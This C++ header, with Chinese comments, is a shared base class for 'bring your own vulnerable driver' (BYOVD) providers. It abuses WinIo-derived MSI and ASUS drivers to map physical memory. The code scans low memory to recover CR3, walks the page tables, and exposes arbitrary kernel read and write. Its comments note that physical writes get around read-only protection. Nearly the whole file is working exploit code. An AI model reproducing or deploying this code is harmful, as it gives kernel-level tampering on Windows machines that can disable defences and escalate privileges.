// WinIoPhysMapBase.h - WinIo 系「物理内存映射型」BYOVD provider 共享骨架
//
// EneTechIo64 / AsIO2 / AsIO3 都属于 WinIo 代码衍生（MSI Dragon Center、ASUS GPU
// Tweak 一/二代），读写链路完全相同，仅 Map/Unmap 的 IOCTL 与请求结构不同：
//   1. Map/Unmap 物理内存（把物理页映射到用户态虚拟地址）
//   2. 低 1MB 物理内存扫描提取 CR3（PROCESSOR_START_BLOCK 特征字节）
//   3. VA→PA 页表遍历（page walk，4 级页表，支持 1GB/2MB 大页）
//   4. 逐页 read/write 虚拟地址（物理写天然绕过只读保护）
//
// 本骨架把 2/3/4 固化，子类只需实现 Map/Unmap（纯虚）与 provider 元数据。
// 参考 KDU：pagewalk.cpp / sup.cpp / halamd64.h（(C) AUTHORS）
#pragma once

#include "KernelRw.h"

namespace receipt {

// ============ HAL 结构（CR3 提取，复刻 KDU halamd64.h） ============
namespace winio_hal {

#pragma pack(push,2)
typedef struct _FAR_JMP_16 {
    UCHAR  OpCode;
    USHORT Offset;
} FAR_JMP_16;

typedef struct _FAR_TARGET_32 {
    ULONG Offset;
    USHORT Selector;
} FAR_TARGET_32;

typedef struct _PSEUDO_DESCRIPTOR_32 {
    USHORT Limit;
    ULONG Base;
} PSEUDO_DESCRIPTOR_32;
#pragma pack(pop)

typedef union _KGDTENTRY64 {
    struct {
        USHORT LimitLow;
        USHORT BaseLow;
        union {
            struct { UCHAR BaseMiddle, Flags1, Flags2, BaseHigh; } Bytes;
            struct {
                ULONG BaseMiddle : 8;
                ULONG Type : 5;
                ULONG Dpl : 2;
                ULONG Present : 1;
                ULONG LimitHigh : 4;
                ULONG System : 1;
                ULONG LongMode : 1;
                ULONG DefaultBig : 1;
                ULONG Granularity : 1;
                ULONG BaseHigh : 8;
            } Bits;
        };
        ULONG BaseUpper;
        ULONG MustBeZero;
    };
    ULONG64 Alignment;
} KGDTENTRY64, * PKGDTENTRY64;

typedef struct _KDESCRIPTOR {
    USHORT Pad[3];
    USHORT Limit;
    PVOID Base;
} KDESCRIPTOR, * PKDESCRIPTOR;

typedef struct _KSPECIAL_REGISTERS {
    ULONG64 Cr0;
    ULONG64 Cr2;
    ULONG64 Cr3;
    ULONG64 Cr4;
    ULONG64 KernelDr0;
    ULONG64 KernelDr1;
    ULONG64 KernelDr2;
    ULONG64 KernelDr3;
    ULONG64 KernelDr6;
    ULONG64 KernelDr7;
    KDESCRIPTOR Gdtr;
    KDESCRIPTOR Idtr;
    USHORT Tr;
    USHORT Ldtr;
    ULONG MxCsr;
    ULONG64 DebugControl;
    ULONG64 LastBranchToRip;
    ULONG64 LastBranchFromRip;
    ULONG64 LastExceptionToRip;
    ULONG64 LastExceptionFromRip;
    ULONG64 Cr8;
    ULONG64 MsrGsBase;
    ULONG64 MsrGsSwap;
    ULONG64 MsrStar;
    ULONG64 MsrLStar;
    ULONG64 MsrCStar;
    ULONG64 MsrSyscallMask;
} KSPECIAL_REGISTERS, * PKSPECIAL_REGISTERS;

typedef struct _KPROCESSOR_STATE {
    KSPECIAL_REGISTERS SpecialRegisters;
    CONTEXT ContextFrame;
} KPROCESSOR_STATE, * PKPROCESSOR_STATE;

typedef struct _PROCESSOR_START_BLOCK* PPROCESSOR_START_BLOCK;

#define WINIO_PSB_GDT32_MAX 3

typedef struct _PROCESSOR_START_BLOCK {
    FAR_JMP_16 Jmp;
    ULONG CompletionFlag;
    PSEUDO_DESCRIPTOR_32 Gdt32;
    PSEUDO_DESCRIPTOR_32 Idt32;
    KGDTENTRY64 Gdt[WINIO_PSB_GDT32_MAX + 1];
    ULONG64 TiledCr3;
    FAR_TARGET_32 PmTarget;
    FAR_TARGET_32 LmIdentityTarget;
    PVOID LmTarget;
    PPROCESSOR_START_BLOCK SelfMap;
    ULONG64 MsrPat;
    ULONG64 MsrEFER;
    KPROCESSOR_STATE ProcessorState;
} PROCESSOR_START_BLOCK, * PPROCESSOR_START_BLOCK;

} // namespace winio_hal

// 编译期锁定关键偏移（复刻 KDU halamd64.h 的结构布局，偏移必须与真实内核 HAL 一致）。
// 注意：KGDTENTRY64 是 16 字节（WDK 官方定义，含 BaseUpper+MustBeZero），非 8 字节。
static_assert(FIELD_OFFSET(winio_hal::KSPECIAL_REGISTERS, Cr3) == 0x10, "Cr3 offset must be 0x10");
static_assert(FIELD_OFFSET(winio_hal::PROCESSOR_START_BLOCK, LmTarget) == 0x70, "LmTarget offset must be 0x70");
static_assert(FIELD_OFFSET(winio_hal::PROCESSOR_START_BLOCK, ProcessorState) == 0x90, "ProcessorState offset must be 0x90");


// ============ WinIo 物理映射共享骨架 ============
struct WinIoPhysMapBase : KernelRwProviderBase {
    // 子类实现：Map/Unmap 物理内存（不同驱动 IOCTL/请求结构/AES 握手不同）。
    // Map 成功返回映射后的用户态虚拟地址，并回填 section 句柄与引用对象（供 Unmap）。
    virtual void* MapPhysicalMemory(uint64_t pa, uint32_t size, HANDLE* section, void** refObj) = 0;
    virtual void UnmapPhysicalMemory(void* mapped, HANDLE section, void* refObj) = 0;

    bool ReadPhysicalMemory(uint64_t pa, void* buffer, uint32_t size) {
        if (size == 0) return true;
        HANDLE section; void* refObj;
        void* mapped = MapPhysicalMemory(pa, size, &section, &refObj);
        if (!mapped) return false;
        bool ok = false;
        __try {
            memcpy(buffer, mapped, size);
            ok = true;
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            ok = false;
        }
        UnmapPhysicalMemory(mapped, section, refObj);
        return ok;
    }

    bool WritePhysicalMemory(uint64_t pa, const void* buffer, uint32_t size) {
        if (size == 0) return true;
        HANDLE section; void* refObj;
        void* mapped = MapPhysicalMemory(pa, size, &section, &refObj);
        if (!mapped) return false;
        bool ok = false;
        __try {
            memcpy(mapped, buffer, size);
            ok = true;
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            ok = false;
        }
        UnmapPhysicalMemory(mapped, section, refObj);
        return ok;
    }

    static bool IsCanonical(uint64_t addr) {
        // LA48：bit 48-63 必须是 bit 47 的符号扩展
        return ((addr >> 47) & 1) ? ((addr >> 48) == 0xFFFF) : ((addr >> 48) == 0);
    }

    // 低 1MB 物理内存扫描，提取 CR3（PROCESSOR_START_BLOCK）
    bool QueryRootTable(uint64_t* cr3) {
        HANDLE section; void* refObj;
        void* lowStub = MapPhysicalMemory(0, 0x100000, &section, &refObj);
        if (!lowStub) return false;

        uint64_t rootTable = 0;
        uint64_t cr3Offset = FIELD_OFFSET(winio_hal::PROCESSOR_START_BLOCK, ProcessorState)
                             + FIELD_OFFSET(winio_hal::KSPECIAL_REGISTERS, Cr3);
        uint64_t lmTargetOffset = FIELD_OFFSET(winio_hal::PROCESSOR_START_BLOCK, LmTarget);

        __try {
            for (uint64_t offset = 0x1000; offset < 0x100000; offset += 0x1000) {
                uint64_t jmp = *reinterpret_cast<uint64_t*>(reinterpret_cast<uint8_t*>(lowStub) + offset);
                if (0x00000001000600E9ULL != (0xffffffffffff00ffULL & jmp))
                    continue;
                uint64_t lmTarget = *reinterpret_cast<uint64_t*>(reinterpret_cast<uint8_t*>(lowStub) + offset + lmTargetOffset);
                if (!IsCanonical(lmTarget))
                    continue;
                rootTable = *reinterpret_cast<uint64_t*>(reinterpret_cast<uint8_t*>(lowStub) + offset + cr3Offset);
                break;
            }
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            rootTable = 0;
        }

        UnmapPhysicalMemory(lowStub, section, refObj);
        *cr3 = rootTable;
        return rootTable != 0;
    }

    // VA→PA 页表遍历（4 级，LA48，支持 1GB/2MB 大页）
    bool VirtualToPhysical(uint64_t va, uint64_t* pa) {
        uint64_t cr3 = 0;
        if (!QueryRootTable(&cr3)) return false;

        uint64_t table = cr3 & 0x000ffffffffff000ULL;
        for (int level = 0; level < 4; level++) {
            int shift = 39 - level * 9;
            uint64_t selector = (va >> shift) & 0x1ff;
            uint64_t entry = 0;
            if (!ReadPhysicalMemory(table + selector * 8, &entry, 8)) return false;
            if (!(entry & 1)) return false;  // not present

            if (entry & 0x80) {  // large page (PS bit)
                if (shift == 30) {  // PDPT → 1GB
                    *pa = (entry & 0x000fffffc0000000ULL) + (va & 0x3fffffffULL);
                    return true;
                }
                if (shift == 21) {  // PD → 2MB
                    *pa = (entry & 0x000fffffffe00000ULL) + (va & 0x1fffffULL);
                    return true;
                }
            }
            table = entry & 0x000ffffffffff000ULL;
        }
        *pa = table + (va & 0xfffULL);
        return true;
    }

    bool readMemory(uint64_t addr, void* buffer, uint64_t size) override {
        if (size == 0) return true;
        uint8_t* dst = reinterpret_cast<uint8_t*>(buffer);
        uint64_t done = 0;
        while (done < size) {
            uint64_t curVa = addr + done;
            uint64_t pageOff = curVa & 0xfffULL;
            uint64_t chunk = size - done;
            if (chunk > 0x1000 - pageOff) chunk = 0x1000 - pageOff;
            uint64_t pa = 0;
            if (!VirtualToPhysical(curVa, &pa)) return false;
            if (!ReadPhysicalMemory(pa, dst + done, static_cast<uint32_t>(chunk))) return false;
            done += chunk;
        }
        return true;
    }

    bool writeMemory(uint64_t addr, const void* buffer, uint64_t size) override {
        if (size == 0) return true;
        const uint8_t* src = reinterpret_cast<const uint8_t*>(buffer);
        uint64_t done = 0;
        while (done < size) {
            uint64_t curVa = addr + done;
            uint64_t pageOff = curVa & 0xfffULL;
            uint64_t chunk = size - done;
            if (chunk > 0x1000 - pageOff) chunk = 0x1000 - pageOff;
            uint64_t pa = 0;
            if (!VirtualToPhysical(curVa, &pa)) return false;
            if (!WritePhysicalMemory(pa, src + done, static_cast<uint32_t>(chunk))) return false;
            done += chunk;
        }
        return true;
    }

    // 物理写天然绕过虚拟地址只读保护（直接写物理 RAM）
    bool writeToReadOnlyMemory(uint64_t addr, const void* buffer, uint32_t size) override {
        return writeMemory(addr, buffer, size);
    }
};

} // namespace receipt
